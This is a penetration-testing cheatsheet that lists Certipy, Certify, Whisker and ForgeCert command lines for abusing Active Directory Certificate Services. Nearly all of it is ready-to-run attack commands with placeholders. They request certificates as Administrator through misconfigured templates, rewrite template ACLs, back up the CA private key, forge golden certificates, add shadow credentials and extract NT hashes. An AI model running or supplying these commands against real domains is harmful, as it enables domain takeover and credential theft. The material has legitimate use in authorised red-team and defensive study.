# Certipy & Certify Cheatsheet

{% tabs %}
{% tab title="Linux (Certipy)" %}
```bash
# Enumerate CAs and vulnerable templates
certipy find -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout

# ESC1 / ESC6 request
certipy req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<TEMPLATE>' -upn Administrator@<DOMAIN>

# ESC3 (Enrollment Agent)
certipy req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> -template '<AGENT_TEMPLATE>'
certipy req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<TARGET_TEMPLATE>' -on-behalf-of '<DOMAIN_SHORT>\Administrator' -pfx '<AGENT.pfx>'

# ESC4 (Modify template ACL & backup original)
certipy template -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -template '<TEMPLATE>' -save-old
certipy template -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -template '<TEMPLATE>' -configuration '<TEMPLATE>.json'

# ESC7 (CA ACL)
certipy ca -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> -add-officer '<USER>'
certipy ca -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> -issue-request <REQ_ID>

# CA private key backup & Golden Certificate forgery
certipy ca -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> -backup
certipy forge -ca-pfx '<CA_NAME>.pfx' -upn 'Administrator@<DOMAIN>' -subject 'CN=Administrator,CN=Users,<BASE_DN>' -out forged_admin.pfx

# Shadow Credentials (auto add + PKINIT + UnPAC-the-Hash)
certipy shadow auto -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -account '<TARGET>'

# PKINIT Auth + UnPAC-the-Hash (outputs .ccache + NT hash)
certipy auth -pfx cert.pfx -dc-ip <DC_IP>
```
{% endtab %}
{% tab title="Windows (Certify / Whisker / ForgeCert)" %}
```cmd
:: Enumerate
Certify.exe find /vulnerable
Certify.exe find /ca:<CA_HOST>\<CA_NAME>

:: ESC1 / ESC6
Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<TEMPLATE> /altname:Administrator@<DOMAIN>

:: ESC3
Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<AGENT_TEMPLATE>
Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<TARGET_TEMPLATE> /onbehalfof:<DOMAIN_SHORT>\Administrator /enrollcert:<AGENT.pfx> /enrollcertpw:<PASS>

:: Shadow Credentials (Whisker)
Whisker.exe add /target:<TARGET> /domain:<DOMAIN> /dc:<DC>
Whisker.exe remove /target:<TARGET> /DeviceID:<GUID>

:: Golden Certificate (ForgeCert)
ForgeCert.exe --CaCertPath C:\AD\Tools\ca.pfx --CaCertPassword <CA_PASS> --Subject "CN=Administrator" --SubjectAltName Administrator@<DOMAIN> --NewCertPath C:\AD\Tools\loot\forged_admin.pfx --NewCertPassword P@ss123!
```
{% endtab %}
{% endtabs %}

### OpenSSL PEM → PFX Conversion
```bash
openssl pkcs12 -in cert.pem -inkey key.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx
```

